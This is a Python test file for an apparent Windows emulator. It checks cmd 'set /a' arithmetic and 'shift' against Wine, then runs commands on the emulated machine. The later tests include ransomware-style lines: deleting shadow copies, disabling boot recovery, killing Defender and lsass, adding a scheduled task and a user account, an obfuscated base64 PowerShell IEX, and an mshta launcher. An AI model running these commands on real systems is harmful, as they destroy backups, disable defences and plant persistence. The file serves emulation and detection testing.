    # An assignment inside what is assigned.
    ("set WINE_foo=3\nset /a WINE_foo+=3+(WINE_foo=4)", "11//"),
    ("set WINE_foo=2\nset /a WINE_bar=3+(WINE_foo=6)", "6/9/"),
    ("set WINE_foo=2\nset /a WINE_bar=3+(WINE_foo=6,WINE_baz=7)", "6/10/7"),
    ("set WINE_foo=2\nset /a WINE_bar=WINE_foo=7", "7/7/"),
    # Quotes are taken out before anything is read.
    ('set /a "WINE_foo=1"', "1//"),
    ('set /a "WINE_foo=1","WINE_bar=2"', "1/2/"),
    ('set /a ""WINE_foo=1","WINE_bar=2""', "1/2/"),
    ('set /a ""WINE_foo=1","WINE_bar=2"","WINE_baz=3"', "1/2/3"),
    ('set /a """"""WINE_foo=1","WINE_bar=5""","WINE_baz=2""', "1/5/2"),
    ('set /a WINE_foo="3"+"4"+"5+6"', "18//"),
    ('set WINE_foo=3\nset /a WINE_bar="WINE_""foo"+4', "3/7/"),
    # The two characters of an operator may stand apart.
    (
        "set WINE_foo=4\nset WINE_bar=5\n"
        "set /a     WINE_foo   +    = 6\nset /a     WINE_bar     *    = WINE_foo",
        "10/50/",
    ),
    (
        "set WINE_foo=4\nset WINE_bar=5\n"
        'set /a     WINE_foo   +    = "6  < < 7"\n'
        "set /a     WINE_bar     *    = WINE_foo  +  WINE_foo",
        "772/7720/",
    ),
    # What `cmd` cannot read changes nothing.
    ("set /a     WINE_foo=6 7", "//"),
    ("set /a     WINE_ var1=8", "//"),
    ("set WINE_foo=4\nset /a =4", "4//"),
    ("set WINE_foo=4\nset /a *=4", "4//"),
    ('set WINE_foo=4\nset /a ^>=4"', "4//"),
    ('set WINE_foo=4\nset /a ^<=4"', "4//"),
    ("set WINE_foo=4\nset /a WINE_foo^>^<=4", "4//"),
    ("set WINE_foo=4\nset /a WINE_foo^>^>^>=4", "4//"),
    # Signs and their kin before a number, as many as there are.
    ("set /a WINE_foo=-1", "-1//"),
    ("set /a WINE_foo=--1", "1//"),
    ("set /a WINE_foo=3--3", "6//"),
    ("set /a WINE_foo=3---3", "0//"),
    ("set /a WINE_foo=3----3", "6//"),
    ("set /a WINE_foo=-~1", "2//"),
    ("set /a WINE_foo=~-1", "0//"),
    ("set /a WINE_foo=3+-~1", "5//"),
    ("set /a WINE_foo=3+~-1", "3//"),
    ("set /a WINE_foo=!!1", "1//"),
    ("set /a WINE_foo=!!0", "0//"),
    ("set /a WINE_foo=~~1", "1//"),
    ("set /a WINE_foo=~~0", "0//"),
    ("set /a WINE_foo=+-1", "-1//"),
    ("set /a WINE_foo=-+1", "-1//"),
    ("set /a WINE_foo=++1", "1//"),
    ("set /a WINE_foo=!~1", "0//"),
    ("set /a WINE_foo=~!1", "-1//"),
    ("set /a WINE_foo=!-1", "0//"),
    ("set /a WINE_foo=-!1", "0//"),
    ("set /a WINE_foo=!-0", "1//"),
    ("set /a WINE_foo=-!0", "-1//"),
]


def test_set_a_reckons_as_cmd_does(land: Process) -> None:
    """Wine: programs/cmd/tests/test_builtins.cmd, "set /a". In a batch file nothing is
    printed; on a command line the answer is, with no new line after it."""
    clear = "set WINE_foo=\nset WINE_bar=\nset WINE_baz=\n"
    show = "echo %WINE_foo%/%WINE_bar%/%WINE_baz%\n"
    lines = "".join(f"{clear}{row}\n{show}" for row, _ in AMOUNTS)
    assert batch(land, "amounts.bat", lines) == [wanted for _, wanted in AMOUNTS]
    from ouroboros.emulation.os.windows.cmd.command import command_of
    from ouroboros.emulation.os.windows.cmd.line import Session
    from ouroboros.emulation.os.windows.cmd.shell import follow

    def said(line: str) -> str:
        session = Session(land, {"X": " -0x10zz"})  # ty: ignore[invalid-argument-type]
        return follow(session, command_of(f"cmd /c {line}"))

    assert said("set /a 1+2") == "3"
    assert said("set /a y=0x10+010, z=y*2") == "48"
    # A group is a number like any other, though Wine's own reader loses its place there.
    assert said("set /a (4+2)-3") == "3"
    # 32 bits wrap round, and a variable is read as far as it is a number.
    assert said("set /a 2147483647+1") == "-2147483648"
    assert said("set /a x+1") == "-15"
    # A division by nothing, a number that is none and no amount at all are refused.
    for refused in ("set /a 7/0", "set /a 08", "set /a 12abc", "set /a"):
        assert batch(land, "refused.bat", f"{refused}\necho %errorlevel%") == ["1"]


SHIFTS = """\
call :shiftFun "p1" "p2" p3 /p4a/p4b p5
goto :eof
:shiftFun
echo '%0'/'%~0' '%1'/'%~1' '%2' '%3' '%4' '%5' '%*'
shift
echo '%0'/'%~0' '%1'/'%~1' '%2' '%3' '%4' '%5' '%*'
shift@tab@ /1
echo '%0'/'%~0' '%1'/'%~1' '%2' '%3' '%4' '%5' '%*'
shift /2
echo '%0'/'%~0' '%1'/'%~1' '%2' '%3' '%4' '%5' '%*'
shift /-1
echo '%0'/'%~0' '%1'/'%~1' '%2' '%3' '%4' '%5' '%*'
shift /0
echo '%0'/'%~0' '%1'/'%~1' '%2' '%3' '%4' '%5' '%*'
"""

AGAIN = """\
set WINE_X=first
call :show %%WINE_X%% %%%%WINE_X%%%%
call :run set WINE_Y=%%WINE_X%%
echo %WINE_Y%
goto :eof
:show
echo '%1' '%2'
goto :eof
:run
%*
"""


def test_shift_moves_the_arguments_and_all_of_them_stay_as_written(land: Process) -> None:
    """Wine: programs/cmd/tests/test_builtins.cmd, "Testing SHIFT": `shift` moves the
    arguments from a place on, a place that is none changes nothing, and `%*` is what
    was written whatever was shifted. `call` puts the variables in a second time
    (Wine's `WCMD_call`), which is how a batch file runs a command it has put together."""
    every = '\'"p1" "p2" p3 /p4a/p4b p5\''
    assert batch(land, "shifts.bat", SHIFTS) == [
        f"':shiftFun'/':shiftFun' '\"p1\"'/'p1' '\"p2\"' 'p3' '/p4a/p4b' 'p5' {every}",
        f"'\"p1\"'/'p1' '\"p2\"'/'p2' 'p3' '/p4a/p4b' 'p5' '' {every}",
        f"'\"p1\"'/'p1' 'p3'/'p3' '/p4a/p4b' 'p5' '' '' {every}",
        f"'\"p1\"'/'p1' 'p3'/'p3' 'p5' '' '' '' {every}",
        f"'\"p1\"'/'p1' 'p3'/'p3' 'p5' '' '' '' {every}",
        f"'p3'/'p3' 'p5'/'p5' '' '' '' '' {every}",
    ]
    assert batch(land, "again.bat", AGAIN) == ["'first' '%WINE_X%'", "first"]
    assert shown(land, "echo all of it a  b>all.bat & all.bat") == []
    assert batch(land, "all.bat", "echo [%*]") == ["[]"]
    assert shown(land, 'all.bat a  "b c" d,e') == ['[a  "b c" d,e]']


def test_commands_change_the_made_up_machine(land: Process) -> None:
    """Wine: programs/sc, programs/net, programs/taskkill, programs/attrib, programs/schtasks
    (what each leaves behind); certutil's `-decode` is base64 between two marker lines."""
    import base64

    from ouroboros.emulation.os.windows import com, processes, winfs

    store = land.store  # ty: ignore[unresolved-attribute]
    started(land, 'cmd /c sc create upd binPath= "C:\\x.exe" & sc start upd')
    assert store.service_states["upd"] == 4
    started(land, "net stop upd")
    assert store.service_states["upd"] == 1
    started(land, "taskkill /f /im MsMpEng.exe")
    assert "MsMpEng.exe" not in {one[3] for one in processes.alive(land)}
    notes = HOME + "\\notes.txt"
    winfs.write_path(land, notes, b"x")
    started(land, f"attrib +h +s {notes}")
    assert call(land, "GetFileAttributesA", text(land, notes, False))[0] == 0x26
    assert com.instances(land, "win32_shadowcopy")
    started(
        land,
        "cmd.exe /c vssadmin delete shadows /all /quiet"
        " & bcdedit /set {default} recoveryenabled no",
    )
    assert com.instances(land, "win32_shadowcopy") == []
    assert store.made["boot setting"] == {"recoveryenabled": "no"}
    started(land, "schtasks /create /tn upd /tr calc.exe /sc onlogon")
    started(land, "net user helper Passw0rd /add")
    assert "upd" in store.made["task"] and "helper" in store.made["account"]
    body = (
        b"-----BEGIN CERTIFICATE-----\r\n"
        + base64.b64encode(b"hello")
        + b"\r\n-----END CERTIFICATE-----\r\n"
    )
    winfs.write_path(land, HOME + "\\in.txt", body)
    started(land, "certutil -decode in.txt out.bin")
    assert store.files[HOME + "\\out.bin"] == b"hello"


def test_powershell_and_script_host_text_is_read(land: Process) -> None:
    """PowerShell's aliases, joined strings and encoded text; a script's objects and calls."""
    import base64

    from ouroboros.emulation.os.windows import winfs

    store = land.store  # ty: ignore[unresolved-attribute]
    started(land, "powershell -c \"sc 'C:\\Users\\m.keller\\p.txt' ('h'+'i'); kill -Name lsass\"")
    assert store.files[HOME + "\\p.txt"] == b"hi\r\n"
    assert "lsass.exe" in store.ended
    inner = base64.b64encode(b"cmd /c echo deep> q.txt").decode()
    seen = len(land.engine.events)
    started(
        land,
        "powershell I`EX ([Text.Encoding]::UTF8.GetString("
        f"[Convert]::FromBase64String('{inner}')))",
    )
    assert store.files[HOME + "\\q.txt"] == b"deep\r\n"
    assert "decoded command" in {event.kind for event in land.engine.events[seen:]}
    script = 'Set s = CreateObject("WScript.Shell")\r\ns.Run "cmd /c echo vb> v.txt", 0\r\n'
    winfs.write_path(land, HOME + "\\a.vbs", script.encode())
    started(land, "wscript //nologo a.vbs")
    assert store.files[HOME + "\\v.txt"] == b"vb\r\n"
    started(
        land,
        'mshta vbscript:CreateObject("WScript.Shell").Run("cmd /c echo m> m.txt",0)(window.close)',
    )
    assert store.files[HOME + "\\m.txt"] == b"m\r\n"
